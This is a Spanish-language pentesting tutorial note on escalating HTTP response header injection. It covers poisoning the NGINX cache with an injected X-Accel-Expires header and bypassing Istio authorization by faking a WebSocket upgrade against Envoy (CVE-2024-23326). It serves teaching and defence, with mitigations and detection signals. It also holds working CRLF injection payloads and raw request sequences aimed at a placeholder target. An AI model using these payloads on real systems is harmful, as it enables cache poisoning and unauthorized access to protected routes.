---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - HTTP/CRLF
Descripción: "La otra mitad del impacto de una cabecera inyectada: forzar la caché compartida de NGINX y tunelizar peticiones a través de la autorización de Istio"
Fecha de actualización: 2026-12-29
Nota previa: "[[24 - Impacto real de una response header injection]]"
Nota siguiente: "[[26 - Playbook de ataques HTTP]]"
Area: "[[HTTP Attacks.base|HTTP Attacks]]"
---

La nota anterior agota el impacto de una cabecera inyectada **en el navegador de la víctima**. Falta la otra mitad, y en una arquitectura moderna suele ser la más grave: <mark style="background: #ADCCFFA6;">la respuesta no la consume solo el navegador — antes pasa por un proxy inverso, una CDN y, en Kubernetes, un *sidecar* que decide si la petición estaba autorizada</mark>.

Esos componentes toman decisiones leyendo cabeceras de respuesta. Si controlas una, controlas la decisión. El cambio de marco es importante para el triaje: aquí el impacto no depende del navegador de la víctima, así que **no hay que argumentar qué navegador usa el objetivo**.

> [!important]+ La premisa que hay que entender antes de nada
> Ninguno de los dos ataques de esta nota es un bug del proxy en sentido estricto. <mark style="background: #8000E1A6;">El proxy se comporta exactamente como su documentación dice, dado lo que la aplicación le envía</mark>. La vulnerabilidad sigue siendo la *response header injection* de la aplicación — lo que cambia es que su impacto escala a la infraestructura compartida. En un informe esto importa: el hallazgo se reporta contra la app, y el proxy se menciona como amplificador.

# Forzar la caché de NGINX con `X-Accel-Expires`

NGINX decide si cachea una respuesta leyendo `Cache-Control` y `Expires`. Una aplicación que manda `Cache-Control: no-cache, no-store, must-revalidate` con `Expires: 0` no se cachea nunca, y así se comprueba:

```shell-session
$ curl -sI "https://target/perfil" | grep -i x-cache-status
X-Cache-Status: MISS      # y sigue siendo MISS en cada petición
```

Lo que casi nadie sabe es que NGINX tiene una cabecera **propia y no estándar** que pisa a las dos anteriores:

| Cabecera | Origen | Precedencia |
| - | - | - |
| `Expires` | HTTP estándar | La más baja |
| `Cache-Control` | HTTP estándar | Pisa a `Expires` |
| **`X-Accel-Expires`** | Extensión de NGINX | <mark style="background: #FFB86CA6;">Pisa a las dos</mark> |

`X-Accel-Expires` está pensada para que un backend controle la caché de NGINX sin afectar a los clientes, y por eso **NGINX la elimina de la respuesta antes de entregarla**. Esa es justo la propiedad que la hace un buen vector: no aparece en la respuesta que ve el pentester.

```http
GET /perfil?x=%0d%0aX-Accel-Expires:%205 HTTP/1.1
Host: target
```

```shell-session
$ curl -sI "https://target/perfil?x=%0d%0aX-Accel-Expires:%205" | grep -i x-cache
X-Cache-Status: MISS
$ curl -sI "https://target/perfil?x=%0d%0aX-Accel-Expires:%205" | grep -i x-cache
X-Cache-Status: HIT       # cacheada pese al no-cache de la aplicación
```

## La limitación que decide la severidad

<mark style="background: #FF5582A6;">La clave de caché por defecto de NGINX es la URI completa, query string incluida</mark>. Como el payload viaja *en* la query string, la entrada envenenada solo la sirve quien pida esa URI exacta — es decir, quien haga clic en tu enlace. Eso lo deja en el mismo nivel de impacto que un XSS reflejado, no en el de un [[01 - Introducción a Web Cache Poisoning|cache poisoning]] clásico.

Hay dos formas de subirlo de nivel, y conviene probar las dos antes de reportar:

1. **Encontrar una inyección que no entre por la clave de caché** — una cabecera de petición reflejada en la respuesta, un parámetro `unkeyed`. Si el payload no forma parte de la clave, la entrada envenenada se sirve a **todo el que visite la página normal**. Es el objetivo real, y la metodología para encontrar esos parámetros está en [[02 - Identificación de parámetros unkeyed]].
2. **Encadenar con una inyección en el `Host`** — si la página construye sus enlaces a partir del `Host`, una sola petición con `Host` malicioso **y** el `X-Accel-Expires` inyectado deja cacheada una copia cuyos enlaces apuntan al atacante. Todo el que abra esa URL recibe la versión envenenada. Es la misma mecánica que el [[09 - Web Cache Poisoning por Host Header|cache poisoning por Host Header]], pero habilitada por la inyección en vez de por una caché mal configurada.

# Tunelizar peticiones a través de Istio

Este es el que cambia el modelo de amenaza de una aplicación en Kubernetes, y merece entenderse paso a paso porque el mecanismo no es evidente.

## Cómo decide un proxy que la conexión dejó de ser HTTP

Cuando un cliente pide pasar a WebSocket, el intercambio canónico es:

```http
GET /chat HTTP/1.1
Upgrade: websocket
Connection: Upgrade

HTTP/1.1 101 Switching Protocols      ← el servidor CONFIRMA con un 101
Upgrade: websocket
Connection: Upgrade
```

A partir del `101`, el proxy deja de interpretar la conexión como HTTP y se limita a **copiar bytes** entre cliente y backend. Deja de aplicar reglas, porque ya no entiende lo que pasa por ahí. Ese es el punto crítico.

La divergencia entre implementaciones es la vulnerabilidad:

| Proxy | Qué exige para dar el upgrade por bueno | ¿Explotable con header injection? |
| - | - | - |
| **NGINX** | `Upgrade: websocket` en la petición **y status `101`** en la respuesta | <mark style="background: #FFB8EBA6;">No</mark> — una inyección de cabecera no puede cambiar el código de estado |
| **Envoy** (base de Istio) | `Upgrade` + `Connection: Upgrade` en petición **y** respuesta. <mark style="background: #FF5582A6;">No comprueba el status</mark> | **Sí** |

[RFC 7230 §6.7](https://www.rfc-editor.org/rfc/rfc7230#section-6.7) es inequívoco: el cambio de protocolo lo señala el `101`. Envoy se saltaba esa comprobación y le bastaba con ver el par de cabeceras — que es precisamente lo que una response header injection puede fabricar.

## La cadena completa

Partimos de un `AuthorizationPolicy` de Istio que deniega una ruta:

```yaml
apiVersion: security.istio.io/v1
kind: AuthorizationPolicy
spec:
  action: DENY
  rules:
    - to:
        - operation:
            paths: ["/denied"]
```

```http
GET /denied HTTP/1.1

HTTP/1.1 403 Forbidden
RBAC: access denied.          ← lo genera Envoy, la app ni se entera
```

Ese cuerpo `RBAC: access denied.` es la huella que confirma que la decisión es del *sidecar* y no de la aplicación — dato útil de recon por sí solo.

El ataque, sobre **una sola conexión TCP**:

```http
GET /?x=%0d%0aUpgrade:%20websocket%0d%0aConnection:%20Upgrade HTTP/1.1
Host: target
Upgrade: websocket
Connection: Upgrade

HTTP/1.1 200 OK                ← NO es un 101
Upgrade: websocket             ← inyectadas por nosotros
Connection: Upgrade
```

<mark style="background: #FFB86CA6;">Envoy ve el par de cabeceras en ambos sentidos, da la conexión por tunelizada y pasa a modo copia de bytes</mark>. Sin cerrar el socket, enviamos la petición prohibida:

```http
GET /denied HTTP/1.1
Host: target

HTTP/1.1 200 OK                ← la política ya no se evalúa
```

<mark style="background: #8000E1A6;">La autorización no se ha roto: se ha dejado de aplicar</mark>. Y como la propia aplicación no tenía ningún control sobre `/denied` —delegaba en la malla—, responde con normalidad. Es el mismo error de diseño que explotan los [[11 - Bypass en el perímetro - proxies, middleware y confusión de ruta|bypasses de perímetro]]: la app confía en que alguien de delante ya comprobó.

> [!warning]+ La trampa de versiones al reportarlo
> `CVE-2024-23326` (CWE-444, CVSS 8.2 según el CNA / 5.9 según NVD) se corrige en **Envoy 1.30.2, 1.29.5, 1.28.4 y 1.27.6**: el parche exige el `101` antes de asumir el cambio de protocolo. <mark style="background: #FF5582A6;">Ni el advisory ni NVD publican el mapeo a versiones de Istio</mark>, y la versión que importa es la de Envoy que empaqueta el *sidecar*, no la de Istio. Compruébala dentro del pod antes de afirmar nada:
> ```shell-session
> $ kubectl exec <pod> -c istio-proxy -- pilot-agent request GET server_info | grep version
> ```
> NVD etiqueta el fallo como *"theoretical request smuggling"* porque depende de una inyección previa. En un engagement donde ya has demostrado la inyección, de teórico no tiene nada.

> [!info]+ Trabajo previo: el *WebSocket smuggling* no empezó aquí
> La técnica de abusar del tunelizado para saltarse controles de un proxy es anterior: la investigación de referencia es [`0ang3el/websocket-smuggle`](https://github.com/0ang3el/websocket-smuggle), que explotaba casos donde el atacante sí podía hacer que el backend devolviera un `101`. La aportación de 2024 es que <mark style="background: #FFB8EBA6;">contra Envoy ni siquiera hace falta el `101`</mark>, con lo que basta una inyección de cabecera — un primitivo mucho más común que el control del código de estado.

# Cómo probarlo

```mermaid
flowchart TD
    A["Cabecera de respuesta controlada"] --> B{"¿Hay proxy o CDN delante?<br/>Via, X-Cache, Server, X-Envoy"}
    B -->|NGINX| C["Inyecta X-Accel-Expires: N<br/>y repite la petición"]
    C --> D{"¿X-Cache-Status pasa a HIT?"}
    D -->|Sí| E["¿El payload está en la clave de caché?"]
    E -->|No| F["Cache poisoning compartido<br/>afecta a todo visitante"]
    E -->|Sí| G["Encadena con Host header injection"]
    B -->|"Envoy o Istio"| H["Inyecta Upgrade + Connection<br/>en la respuesta"]
    H --> I["Reutiliza la conexión TCP<br/>y pide la ruta denegada"]
    I --> J["Bypass de AuthorizationPolicy"]
```

El detalle operativo que más falla: el segundo tramo necesita **reutilizar la misma conexión TCP**. Con `curl` normal no vale, porque abre una conexión por petición. Hay que hablar el socket a mano (`openssl s_client -connect target:443`, `ncat --ssl`) o usar un cliente que permita *pipelining* explícito, y mandar las dos peticiones una detrás de otra sin cerrar.

# Mitigación

1. **Arreglar la inyección en la aplicación.** Es la raíz y lo único que cierra ambos vectores a la vez. Todo lo demás es contención.
2. **Actualizar Envoy** a una versión parcheada, y verificarlo en el *sidecar*, no en el `istioctl version` del control plane.
3. **Deshabilitar el soporte de WebSocket en los proxies** si la aplicación no lo necesita. Defensa en profundidad legítima, pero <mark style="background: #FFB8EBA6;">no suficiente por sí sola</mark>: no toca el vector de caché.
4. **No delegar la autorización exclusivamente en la malla.** Una `AuthorizationPolicy` es una capa, no la única: si la app también comprueba, el bypass del *sidecar* no da acceso. Es el principio que falla en todos los casos de esta familia.
5. **Normalizar `X-Accel-Expires` en el borde**: eliminarla de las respuestas de upstream salvo que se use deliberadamente. Lo mismo aplica a `X-Accel-Redirect`, `X-Accel-Buffering` y `X-Accel-Limit-Rate`, que también son cabeceras de control de NGINX.

> [!success]+ Detección
> No hay firmas publicadas, pero las dos cadenas dejan señales claras en los logs del proxy:
> - Una respuesta de upstream que contiene `X-Accel-Expires` cuando la aplicación nunca la emite deliberadamente — <mark style="background: #FF5582A6;">es un indicador de alta fidelidad, porque no hay caso de uso legítimo accidental</mark>.
> - En Envoy, una conexión marcada como *upgraded* cuya respuesta de upstream no fue un `101`, o varias peticiones HTTP distintas registradas sobre una conexión ya tunelizada.
> - El patrón `%0d%0a` o `%0a` en parámetros que acaban reflejados en cabeceras: es la detección de la causa raíz, y la más barata de las tres.

> [!info]+ Fuentes
> - Snyk Labs — [Breaking caches and bypassing Istio RBAC with HTTP response header injection](https://labs.snyk.io/resources/breaking-caches-bypassing-istio-rbac/) (Rory McNamara, 20-jun-2024) — **toda la nota**: la precedencia de `X-Accel-Expires` y que NGINX la elimina, la asimetría NGINX/Envoy ante el `101`, la cadena de bypass del `AuthorizationPolicy` y el encadenado con inyección de `Host`
> - [NVD — CVE-2024-23326](https://nvd.nist.gov/vuln/detail/CVE-2024-23326) (GHSA-vcf8-7238-v74c) — CWE-444; confirma las cuatro ramas de Envoy parcheadas (1.27.6, 1.28.4, 1.29.5, 1.30.2) y que el fallo es aceptar un `200` donde la RFC exige `101`. Verificado el 2026-12-29
> - [RFC 7230 §6.7 — Upgrade](https://www.rfc-editor.org/rfc/rfc7230#section-6.7) — la norma que Envoy incumplía
> - [NGINX — `proxy_cache` y `X-Accel-Expires`](https://nginx.org/en/docs/http/ngx_http_proxy_module.html#proxy_ignore_headers) — documentación de la precedencia y de la lista de cabeceras `X-Accel-*`
> - [`0ang3el/websocket-smuggle`](https://github.com/0ang3el/websocket-smuggle) — el trabajo previo sobre *WebSocket smuggling* contra proxies
